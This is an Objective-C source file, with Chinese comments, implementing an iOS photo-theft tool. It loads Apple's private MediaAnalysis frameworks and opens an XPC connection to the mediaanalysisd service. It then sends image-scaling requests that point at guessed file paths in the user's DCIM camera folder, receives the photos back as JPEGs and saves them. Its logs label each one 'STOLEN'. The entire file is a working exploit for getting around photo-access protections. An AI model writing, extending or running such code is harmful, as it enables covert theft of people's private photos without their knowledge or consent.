#import "WQLPhotoRace.h"
#import "WQLLog.h"
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <errno.h>
#import <sys/stat.h>
#import <CoreImage/CoreImage.h>
#import <CoreVideo/CoreVideo.h>

// 与鸿运 PhotoCollector 完全一致的四个常量
static NSString *const kMADFramework = @"/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis";
static NSString *const kMADServices  = @"/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices";
static NSString *const kMADMachName  = @"com.apple.mediaanalysisd.service.public";
static NSString *const kDCIMRoot     = @"/private/var/mobile/Media/DCIM";

/// 候选 selector：鸿运是用 performSelector 动态调的，编译期拿不到方法名，
/// 所以这里把 mediaanalysisd 历史上出现过的入口都列出来，运行时逐个试
/// respondsToSelector，命中哪个用哪个。
@protocol WQLMADService <NSObject>
- (void)request:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)processRequest:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)handleRequest:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)performRequest:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)submitRequest:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)analyzeRequest:(id)req reply:(void (^)(id result, NSError *error))reply;
- (void)request:(id)req withReply:(void (^)(id result, NSError *error))reply;
@end

#pragma mark - 能力探测工具

static NSArray<NSString *> *WQLPropertyNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    objc_property_t *ps = class_copyPropertyList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = property_getName(ps[i]);
        if (nm) [out addObject:[NSString stringWithUTF8String:nm]];
    }
    if (ps) free(ps);
    return out;
}

static NSArray<NSString *> *WQLMethodNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Method *ms = class_copyMethodList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        SEL s = method_getName(ms[i]);
        const char *nm = sel_getName(s);
        if (nm) [out addObject:[NSString stringWithUTF8String:nm]];
    }
    if (ms) free(ms);
    return out;
}

static NSArray<NSString *> *WQLIvarNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Ivar *ivs = class_copyIvarList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = ivar_getName(ivs[i]);
        const char *tp = ivar_getTypeEncoding(ivs[i]);
        if (nm) [out addObject:[NSString stringWithFormat:@"%s:%s", nm, tp ?: "?"]];
    }
    if (ivs) free(ivs);
    return out;
}

/// 带参数类型编码的方法签名。判断「这个入口收不收 URL/asset」靠类型编码，
/// 只看方法名会被 init/description 这类无关方法淹掉。
static NSArray<NSString *> *WQLMethodSignatures(Class cls, NSArray<NSString *> *keywords) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Method *ms = class_copyMethodList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = sel_getName(method_getName(ms[i]));
        if (!nm) continue;
        NSString *s = [NSString stringWithUTF8String:nm];
        NSString *low = s.lowercaseString;
        BOOL hit = (keywords.count == 0);
        for (NSString *k in keywords) {
            if ([low containsString:k]) { hit = YES; break; }
        }
        if (!hit) continue;
        const char *tp = method_getTypeEncoding(ms[i]);
        [out addObject:[NSString stringWithFormat:@"%@ %s", s, tp ?: "?"]];
    }
    if (ms) free(ms);
    return out;
}

/// 深层 dump：继承链 + ivar + 方法签名。
/// 上一版只看了属性，结果 MADMLScalingRequest 只有三个缩放参数，
/// 图片输入既不在属性也不在方法名里，必须看 ivar 才能找到真正的入口。
static void WQLDumpClassDeep(Class cls, void (^log)(NSString *)) {
    if (!cls) return;
    Class cur = cls;
    int level = 0;
    while (cur && cur != [NSObject class] && level < 5) {
        NSString *tag = (level == 0) ? @"本类" : [NSString stringWithFormat:@"父类%d", level];
        log([NSString stringWithFormat:@"    [%@] %@", tag, NSStringFromClass(cur)]);

        NSArray *ivars = WQLIvarNames(cur);
        log([NSString stringWithFormat:@"      ivar(%lu)：%@", (unsigned long)ivars.count,
             ivars.count ? [ivars componentsJoinedByString:@", "] : @"无"]);

        NSArray *sigs = WQLMethodSignatures(cur, @[@"url", @"path", @"asset", @"image",
                                                   @"file", @"perform", @"analy", @"process",
                                                   @"scale", @"request", @"data", @"encode"]);
        log([NSString stringWithFormat:@"      方法(%lu)：%@", (unsigned long)sigs.count,
             sigs.count ? [sigs componentsJoinedByString:@" | "] : @"无"]);

        cur = class_getSuperclass(cur);
        level++;
    }

    Class meta = object_getClass(cls);
    NSArray *clsSigs = WQLMethodSignatures(meta, @[@"service", @"shared", @"default", @"request",
                                                   @"perform", @"analy", @"process", @"submit"]);
    if (clsSigs.count) {
        log([NSString stringWithFormat:@"      类方法(%lu)：%@", (unsigned long)clsSigs.count,
             [clsSigs componentsJoinedByString:@" | "]]);
    }
}

@interface WQLPhotoRace ()
@property (nonatomic, strong) NSXPCConnection *conn;
@property (nonatomic, strong) id proxy;
@property (nonatomic, assign) BOOL canaryOK;
@property (nonatomic, assign) SEL workingSelector;
- (void)log:(NSString *)fmt, ...;
@end

@implementation WQLPhotoRace

+ (instancetype)shared {
    static WQLPhotoRace *s = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ s = [WQLPhotoRace new]; });
    return s;
}

- (void)log:(NSString *)fmt, ... {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    WQLLogLine(@"[MAD] %@", line);
    if (self.logBlock) self.logBlock(line);
}

#pragma mark - 框架加载

- (BOOL)loadFrameworks {
    void *a = dlopen(kMADFramework.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    void *b = dlopen(kMADServices.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    [self log:@"框架 MediaAnalysis=%s MediaAnalysisServices=%s",
          a ? "ok" : dlerror(), b ? "ok" : "缺"];
    return (a != NULL || b != NULL);
}

- (void)dumpCapabilities {
    [self log:@"===== MAD 能力探测开始 ====="];
    [self loadFrameworks];

    // 1) 请求/结果类是否在
    NSArray *classes = @[@"MADRequest", @"MADMLScalingRequest", @"MADMLScalingResult",
                         @"MADMLEnhancementRequest", @"MADMLEnhancementResult",
                         @"MADVIDocumentRecognitionRequest", @"MADVIDocumentRecognitionResult",
                         @"MADVITextLookupRequest", @"MADVITextLookupResult",
                         @"MADRemoveBackgroundMaskRequest", @"MADRemoveBackgroundMatteRequest",
                         @"MADService"];
    for (NSString *name in classes) {
        Class c = NSClassFromString(name);
        if (!c) { [self log:@"  类 %@ → 不存在", name]; continue; }
        NSArray *props = WQLPropertyNames(c);
        [self log:@"  类 %@ → 有（属性 %lu：%@）", name,
              (unsigned long)props.count,
              props.count ? [props componentsJoinedByString:@","] : @"无"];
    }

    // 2) 关键类的完整结构：MADService 是 XPC 门面，图片入口只能从它的
    //    ivar / 方法签名里找；MADMLScalingRequest 只有缩放参数，不是入口。
    for (NSString *name in @[@"MADService", @"MADRequest",
                             @"MADMLScalingRequest", @"MADMLScalingResult"]) {
        Class c = NSClassFromString(name);
        if (!c) { [self log:@"  深度 dump %@ → 类不存在", name]; continue; }
        [self log:@"  深度 dump %@：", name];
        WQLDumpClassDeep(c, ^(NSString *line) { [self log:@"%@", line]; });
    }

    // 3) XPC 连接
    [self connectService];

    [self log:@"===== MAD 能力探测结束 ====="];
}

- (void)connectService {
    if (self.conn) return;
    NSXPCConnection *c = [[NSXPCConnection alloc] initWithMachServiceName:kMADMachName
                                                                 options:0];
    c.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WQLMADService)];

    __weak typeof(self) weakSelf = self;
    c.interruptionHandler = ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (self) [self log:@"XPC interrupted"];
    };
    c.invalidationHandler = ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (self) [self log:@"XPC invalidated"];
    };
    [c resume];
    self.conn = c;
    self.proxy = [c remoteObjectProxyWithErrorHandler:^(NSError *e) {
        __strong typeof(weakSelf) self = weakSelf;
        if (self) [self log:@"proxy error: %@", e.localizedDescription];
    }];
    [self log:@"XPC 已连 %@，proxy=%@", kMADMachName, self.proxy ? @"有" : @"nil"];

    // 哪个入口真实存在。
    // 注意：这里全部返回 YES 是正常的 —— 这些 selector 是我在 protocol 里声明的，
    // NSXPCInterface 会对声明过的方法一律应答，所以它只能证明「我声明了」，
    // 不能证明服务端有。真正的入口要看上面 MADService 的方法 dump。
    NSArray *sels = @[@"request:reply:", @"processRequest:reply:", @"handleRequest:reply:",
                      @"performRequest:reply:", @"submitRequest:reply:",
                      @"analyzeRequest:reply:", @"request:withReply:"];
    for (NSString *s in sels) {
        SEL sel = NSSelectorFromString(s);
        BOOL ok = [self.proxy respondsToSelector:sel];
        [self log:@"  selector %@ → %@（仅代表 interface 已声明）", s, ok ? @"有" : @"无"];
        if (ok && !self.workingSelector) self.workingSelector = sel;
    }
}

#pragma mark - 结果解码

- (CVPixelBufferRef)copyPixelBufferFromObject:(id)obj CF_RETURNS_RETAINED {
    if (!obj) return NULL;
    if (CFGetTypeID((__bridge CFTypeRef)obj) == CVPixelBufferGetTypeID()) {
        CVPixelBufferRef pb = (__bridge CVPixelBufferRef)obj;
        CVPixelBufferRetain(pb);
        return pb;
    }
    return NULL;
}

/// 把 MADMLScalingResult 变成 JPEG。结果对象可能有 pixelBuffer / image / data 几种形态，
/// 全部按类型识别，不做名字硬编码。
- (NSData *)jpegFromResult:(id)result {
    if (!result) return nil;

    if ([result isKindOfClass:[NSData class]]) return (NSData *)result;
    if ([result isKindOfClass:[UIImage class]]) {
        return UIImageJPEGRepresentation((UIImage *)result, 0.85);
    }

    CVPixelBufferRef pb = [self copyPixelBufferFromObject:result];
    if (!pb) {
        for (NSString *key in WQLPropertyNames([result class])) {
            id v = nil;
            @try { v = [result valueForKey:key]; } @catch (...) { continue; }
            if (!v) continue;
            if ([v isKindOfClass:[NSData class]] && [key.lowercaseString containsString:@"data"]) {
                return (NSData *)v;
            }
            if ([v isKindOfClass:[UIImage class]]) {
                return UIImageJPEGRepresentation((UIImage *)v, 0.85);
            }
            if (CFGetTypeID((__bridge CFTypeRef)v) == CVPixelBufferGetTypeID()) {
                pb = (__bridge CVPixelBufferRef)v;
                CVPixelBufferRetain(pb);
                break;
            }
        }
    }
    if (!pb) return nil;

    CIImage *ci = [CIImage imageWithCVPixelBuffer:pb];
    CVPixelBufferRelease(pb);
    if (!ci) return nil;
    CIContext *ctx = [CIContext contextWithOptions:nil];
    CGImageRef cg = [ctx createCGImage:ci fromRect:ci.extent];
    if (!cg) return nil;
    UIImage *img = [UIImage imageWithCGImage:cg];
    CGImageRelease(cg);
    if (!img) return nil;
    return UIImageJPEGRepresentation(img, 0.85);
}

#pragma mark - 请求构造

/// 用 KVC 把图片路径塞进请求对象。属性名不确定，按候选顺序逐个试，
/// 记录哪个 key 被接受（鸿运也是 KVC + 失败日志的做法）。
- (BOOL)fillRequest:(id)req withURL:(NSURL *)url usedKey:(NSString **)usedKey {
    NSArray *cands = @[@"imageURL", @"assetURL", @"fileURL", @"url", @"path",
                       @"imagePath", @"filePath", @"sourcePath", @"sourceURL",
                       @"inputURL", @"inputPath", @"resourceURL"];
    for (NSString *key in cands) {
        if (![req respondsToSelector:NSSelectorFromString([@"set" stringByAppendingFormat:
                                                           @"%@:", [key capitalizedString]])]) {
            continue;
        }
        @try {
            [req setValue:url forKey:key];
            if (usedKey) *usedKey = key;
            return YES;
        } @catch (NSException *e) {
            [self log:@"  KVC %@ 失败：%@", key, e.reason ?: @"unknown"];
        }
    }
    // 也试字符串路径（有些版本只认 path 字符串）
    for (NSString *key in cands) {
        @try {
            [req setValue:url.path forKey:key];
            if (usedKey) *usedKey = [key stringByAppendingString:@"(path)"];
            return YES;
        } @catch (...) { continue; }
    }
    return NO;
}

/// 发一次请求，同步等回复。成功返回 JPEG 数据。
- (NSData *)requestImageAtPath:(NSString *)path
                         timeout:(NSTimeInterval)timeout
                        usedKey:(NSString **)usedKey {
    if (!self.proxy || !self.workingSelector) return nil;
    Class reqCls = NSClassFromString(@"MADMLScalingRequest");
    if (!reqCls) return nil;

    id req = nil;
    @try {
        req = [[reqCls alloc] init];
        // 缩放参数：鸿运里有 scaledImageWidth/Height 与 scalingModelIndex
        @try { [req setValue:@(256) forKey:@"scaledImageWidth"]; } @catch (...) {}
        @try { [req setValue:@(256) forKey:@"scaledImageHeight"]; } @catch (...) {}
        @try { [req setValue:@(0) forKey:@"scalingModelIndex"]; } @catch (...) {}
    } @catch (NSException *e) {
        [self log:@"请求对象创建失败：%@", e.reason ?: @"unknown"];
        return nil;
    }
    if (![self fillRequest:req withURL:[NSURL fileURLWithPath:path] usedKey:usedKey]) {
        return nil;
    }

    __block NSData *jpg = nil;
    __block BOOL replied = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    void (^reply)(id, NSError *) = ^(id result, NSError *error) {
        replied = YES;
        if (error) {
            [self log:@"reply error: %@", error.localizedDescription];
        } else if (result) {
            // 结果类名打出来，便于以后按真实类名取字段
            [self log:@"reply class=%@", NSStringFromClass([result class])];
            jpg = [self jpegFromResult:result];
        }
        dispatch_semaphore_signal(sem);
    };

    @try {
        id p = self.proxy;
        SEL sel = self.workingSelector;
        // 所有候选入口签名都是 (id 请求, block 回复)，统一按两个参数发，
        // 具体调用哪个方法由运行时 respondsToSelector 选出来的 sel 决定。
        ((void (*)(id, SEL, id, id))objc_msgSend)(p, sel, req, reply);
    } @catch (NSException *e) {
        [self log:@"发送异常：%@", e.reason ?: @"unknown"];
        return nil;
    }

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
                        (int64_t)(timeout * NSEC_PER_SEC)));
    if (!replied) [self log:@"等待回复超时（%.0fs）", timeout];
    return jpg;
}

#pragma mark - canary

/// 先用自己生成的一张 1x1 JPEG 走完整链路：能回图就说明
/// service 可用、selector 正确、KVC 也对了，再去碰 DCIM。
- (BOOL)runCanary {
    NSString *dir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wql_mad"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                             withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [dir stringByAppendingPathComponent:@"pc_canary.jpg"];

    if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        UIGraphicsBeginImageContextWithOptions(CGSizeMake(8, 8), YES, 1);
        [[UIColor redColor] setFill];
        UIRectFill(CGRectMake(0, 0, 8, 8));
        UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
        UIGraphicsEndImageContext();
        NSData *j = UIImageJPEGRepresentation(img, 0.8);
        [j writeToFile:path atomically:YES];
    }

    NSString *usedKey = nil;
    NSData *out = [self requestImageAtPath:path timeout:8 usedKey:&usedKey];
    [self log:@"canary attempts ok=%d key=%@ bytes=%lu",
          out.length > 0, usedKey ?: @"(未命中)",
          (unsigned long)out.length];
    self.canaryOK = (out.length > 0);
    return self.canaryOK;
}

#pragma mark - 主流程

- (NSUInteger)runWithOutDir:(NSString *)outDir {
    if (!outDir.length) return 0;
    [self log:@"===== 相册竞态采集开始 ====="];

    if (![self loadFrameworks]) {
        [self log:@"私有框架加载失败，放弃"];
        return 0;
    }
    [self connectService];
    if (![self runCanary]) {
        [self log:@"canary 不通：service/selector/KVC 有一项不匹配，本轮不扫 DCIM"];
        return 0;
    }

    NSString *photoRoot = [outDir stringByAppendingPathComponent:@"Photos"];
    [[NSFileManager defaultManager] createDirectoryAtPath:photoRoot
                             withIntermediateDirectories:YES attributes:nil error:nil];

    // 目录盲猜：DCIM 下是 100APPLE、101APPLE…；文件是 IMG_0001.HEIC 之类。
    // 范围先压小，跑通再放大，避免几万次无效请求把首轮拖死。
    NSArray *exts = @[@"HEIC", @"JPG", @"heic", @"jpg"];
    NSUInteger saved = 0, attempts = 0, replies = 0;
    NSTimeInterval t0 = [NSDate timeIntervalSinceReferenceDate];

    for (int d = 100; d <= 103; d++) {
        NSString *dirName = [NSString stringWithFormat:@"%dAPPLE", d];
        NSString *dirPath = [kDCIMRoot stringByAppendingPathComponent:dirName];
        NSUInteger dirHits = 0;

        for (int idx = 1; idx <= 60; idx++) {
            if (saved >= 120) break;
            for (NSString *ext in exts) {
                NSString *name = [NSString stringWithFormat:@"IMG_%04d.%@", idx, ext];
                NSString *full = [dirPath stringByAppendingPathComponent:name];
                attempts++;

                NSString *usedKey = nil;
                NSData *jpg = [self requestImageAtPath:full timeout:6 usedKey:&usedKey];
                if (jpg.length == 0) continue;
                replies++;

                NSString *dstDir = [photoRoot stringByAppendingPathComponent:dirName];
                [[NSFileManager defaultManager] createDirectoryAtPath:dstDir
                                         withIntermediateDirectories:YES attributes:nil error:nil];
                NSString *dst = [dstDir stringByAppendingPathComponent:
                                 [name stringByReplacingOccurrencesOfString:@"/" withString:@"_"]];
                NSString *jpgPath = [dst stringByAppendingPathExtension:@"jpg"];
                if ([jpg writeToFile:jpgPath atomically:YES]) {
                    saved++;
                    dirHits++;
                    [self log:@"STOLEN %@ bytes=%lu", name, (unsigned long)jpg.length];
                }
            }
        }
        [self log:@"%d 完成：本轮新偷 %lu 张，累计 %lu（尝试 %lu 次）",
              d, (unsigned long)dirHits, (unsigned long)saved, (unsigned long)attempts];
        if (attempts > 0 && replies == 0 && dirHits == 0 && d >= 100) {
            // 第一个目录整轮没有任何回复，说明连"文件不存在"都没回，
            // 再往下猜只是浪费，直接收手。
            [self log:@"前 %d 目录无任何回复，提前结束", d];
            break;
        }
    }

    NSTimeInterval cost = [NSDate timeIntervalSinceReferenceDate] - t0;
    [self log:@"===== 相册竞态采集结束：%lu 张，尝试 %lu 次，回复 %lu 次，耗时 %.1fs =====",
          (unsigned long)saved, (unsigned long)attempts, (unsigned long)replies, cost];
    return saved;
}

@end